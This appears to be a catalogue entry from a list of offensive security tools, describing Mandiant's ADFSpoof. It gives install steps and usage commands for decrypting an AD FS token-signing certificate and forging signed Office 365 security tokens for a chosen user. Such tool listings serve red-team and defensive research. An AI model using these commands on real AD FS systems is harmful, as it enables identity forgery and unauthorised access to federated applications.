---
name: "ADFSpoof"
url: "https://github.com/mandiant/ADFSpoof"
tagline: "Forge AD FS security tokens"
order: 10
added: 2023-01-10
---

Created by Doug Bienstock [@doughsec](https://twitter.com/doughsec) while at Mandiant FireEye.

ADFSpoof has two main functions:

1. Given the EncryptedPFX blob from the AD FS configuration database and DKM decryption key from Active Directory, produce a usable key/cert pair for token signing.
2. Given a signing key, produce a signed security token that can be used to access a federated application.

This tool is meant to be used in conjunction with ADFSDump. ADFSDump runs on an AD FS server and outputs important information that you will need to use ADFSpoof.

**Install:** 

**Note:** *ADFSpoof requires the installation of a custom fork of the Python Cryptography package, available [here](https://github.com/dmb2168/cryptography).*

```bash
git clone https://github.com/mandiant/ADFSpoof
pip install -r requirements.txt
```

**Usage:** 

```bash
# Decrypt the EncryptedPFX and write to disk
python ADFSpoof.py -b EncryptedPfx.bin DKMkey.bin dump

# Generate a security token for Office365
python ADFSpoof.py -b EncryptedPfx.bin DkmKey.bin -s sts.doughcorp.com o365 --upn robin@doughcorp.co --objectguid {1C1D4BA4-B513-XXX-XXX-3308B907D759
```

Full usage information can be found [here](https://github.com/mandiant/ADFSpoof#usage).

Additional command examples can be found [here](https://github.com/mandiant/ADFSpoof#examples).

![image](https://user-images.githubusercontent.com/100603074/211530527-02e63fe3-5dda-4a81-8895-c140aec4eeca.png)

*Image used from https://github.com/mandiant/ADFSpoof#usage*
